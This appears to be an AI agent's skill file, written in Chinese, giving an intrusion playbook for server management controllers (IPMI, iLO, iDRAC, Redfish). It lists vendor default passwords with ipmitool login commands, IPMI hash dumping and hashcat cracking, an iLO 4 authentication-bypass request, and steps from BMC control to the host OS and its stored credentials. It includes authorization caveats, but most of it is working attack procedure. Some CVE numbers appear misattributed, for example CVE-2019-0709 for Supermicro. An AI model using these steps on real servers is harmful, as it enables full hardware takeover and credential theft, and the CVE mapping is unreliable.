---
name: bmc-redfish-ipmi
description: 带外管理面（BMC/IPMI/iLO/iDRAC/Redfish/Supermicro IPMI）。指纹与厂商区分、IPMI 2.0 RMCP+ 匿名/默认口令（ADMIN/ADMIN、root/calvin、admin/password）、CVE-2013-4786 密文泄露与 hash 离线爆破、iLO4 的 CVE-2017-12542 认证绕过、Supermicro 的 CVE-2019-0709、Redfish 匿名 `/redfish/v1/Systems` 与虚拟媒体挂载、AMI MegaRAC 的 CVE-2023-9225 面、通过虚拟光驱/虚拟 KVM 从带外装系统或改 RAID
whenToUse: 端口 623(UDP IPMI)/443+8443(iLO/iDRAC)/623+80(BMC)/5900 系列出现；内网出现 `iDRAC`/`iLO`/`Supermicro`/`BMC` 指纹；需要绕过 OS 层直接控制服务器时
role: internal
enabled: true
---

# 带外管理面（BMC / IPMI / iLO / iDRAC / Redfish）

## 0. 价值

BMC 是**在操作系统之下**的一台独立小机器：控制电源、挂载虚拟光驱、看 KVM 屏幕、读传感器。
拿到 BMC = 拿到该物理机的绝对控制权，而且**不产生 OS 层日志**。内网横向里这是最高杠杆的一步。

## 1. 指纹

| 端口 | 服务 | 判据 |
|---|---|---|
| 623/udp | IPMI 2.0 RMCP+ | `ipmitool -I lanplus -H <ip> -U x -P x mc info` 有响应（哪怕认证失败） |
| 80/443 | iDRAC (Dell) | 200 + `<title>iDRAC</title>`；`/session?aimgettingdata` |
| 443/8443 | iLO (HPE) | 200 + `Server: iLO`；`/html/login.html`；`/json/login_session` |
| 80/443 | Supermicro BMC | 200 + `<title>Supermicro</title>`；`/cgi/login.cgi` |
| 443 | AMI MegaRAC | 200 + `Redfish` 或 `/redfish/v1` 返回 JSON |
| 5900/5901 | BMC KVM | 需认证，**不要盲连**（会占满单会话） |

## 2. IPMI 面（最高性价比）

### 2.1 匿名 / 默认口令
```
ipmitool -I lanplus -H <ip> -U ADMIN -P ADMIN mc info
ipmitool -I lanplus -H <ip> -U root -P calvin mc info      # HPE 出厂
ipmitool -I lanplus -H <ip> -U admin -P password mc info   # Supermicro 常见
```
`mc info` 成功 → 直接 `ipmitool ... chassis power status` / `sol activate`（串口重定向到 OS console）。

### 2.2 CVE-2013-4786（RAKP 密文泄露）
IPMI 2.0 的 RAKP 协议在认证**失败前**就回传 `HMAC-SHA1(password)` 的 salt+salted hash → 离线爆破（hashcat `-m 7300`）。
```
msf > use auxiliary/scanner/ipmi/ipmi_dumphashes
```
拿到 hash 后：
```
hashcat -m 7300 hashes.txt wordlist.txt
```
**判据**：能拿到 hash 就已是"信息泄露 + 可离线破解"；破解出明文才算 shell 级。不要只凭"623 开放"就报。

### 2.3 枚举
```
ipmitool -I lanplus -H <ip> -U <u> -P <p> user list 1
ipmitool -I lanplus -H <ip> -U <u> -P <p> lan print 1     # 读 BMC 自身 IP/网关
ipmitool -I lanplus -H <ip> -U <u> -P <p> sel elist       # 硬件事件日志（含历史告警）
```

## 3. Redfish（现代 BMC 的标准接口）

```
GET /redfish/v1/                       # 200 且不需认证的不少
GET /redfish/v1/Systems                # 列出服务器
GET /redfish/v1/Systems/1              # 型号/序列号/BIOS 版本/电源状态
GET /redfish/v1/Managers/1/VirtualMedia # 虚拟媒体槽位
```
匿名 200 只是"发现"，**写操作**（`VirtualMedia.InsertMedia`、`Systems/1/Actions/ComputerSystem.Reset`）需要认证。
**红线**：`ComputerSystem.Reset` 会重启生产机 → 未授权时**绝不调用**；只读 `Systems` 证明面存在即可。
`InsertMedia` 挂 ISO 后从带外引导装系统 → 只在演练明确允许"取得服务器控制权"时做，且要先确认目标无业务。

## 4. 厂商特定漏洞

| 目标 | CVE | 判定 |
|---|---|---|
| HPE iLO 4 < 2.53 | CVE-2017-12542 | `POST /rest/v1/login-sessions` body `{"UserName":"","Password":""}` → 返回 session token = 认证绕过（20 字节 `Connection` 头也需要） |
| Supermicro BMC | CVE-2019-0709 / CVE-2019-16661 | `/cgi/ipmi.cgi` 未授权读；`/PSBlock` 等路径 |
| AMI MegaRAC | CVE-2023-9225 等 | `/api/` 未授权 + `Redfish` 越权；先 `GET /redfish/v1/SessionService/Sessions` |
| Dell iDRAC | CVE-2021-21548 等 | `/session?aimgettingdata` 信息泄露；`/wsman` |
| Intel AMT | CVE-2017-5689 | 端口 16992/16993；`GET /index.htm` 200 未认证 |

## 5. 从 BMC 到 OS（取证/接管）

- `ipmitool sol activate` → 拿 OS 串口 console（Linux 需启用 serial console）。
- 虚拟媒体挂 ISO → 重启进救援系统 → 挂载真盘读数据（**会重启，必先确认**）。
- BMC 自身有 `/dev/mmcblk0` 或 SPI flash，导出可读 BMC 配置（含所有 BMC 用户 hash）。
- iDRAC/iLO 的 `racadm`/`hponcfg` 可导出 `config.xml`，里面有 SNMP community、目录服务账号。

## 6. fail-closed 判据

- `ipmitool` 报 `Error: Unable to establish IPMI v2 / RMCP+ session` 且**无 hash 回传** → 只说明认证失败，**不能报 CVE-2013-4786**（必须有 salt+hash 才算）。
- 623 端口 UDP 有响应但 `mc info` 空 → 可能是 IPMI 1.5 或已被 ACL 限制源 IP → 换 `-I lan` 再试一次。
- Redfish `/redfish/v1` 200 但 `/Systems` 401 → 只有服务发现，**不是未授权**。
- iLO `/rest/v1/login-sessions` 返 200 但 body 是错误 JSON → 不是 CVE-2017-12542（要看有没有 `sessionToken`）。
- BMC 页面 200 但登录页有验证码/双因子 → 面存在，弱口令路径窄，记"发现"。

## 7. 工具

`ipmitool`、`msfconsole`（ipmi_dumphashes / ipmi_enum）、`nmap --script ipmi-version,ipmi-cipher-zero`、`redfishtool`、`racadm`（Dell 官方）、`hponcfg`（HPE 官方）。
hashcat 模式：7300 = IPMI2 RAKP HMAC-SHA1。
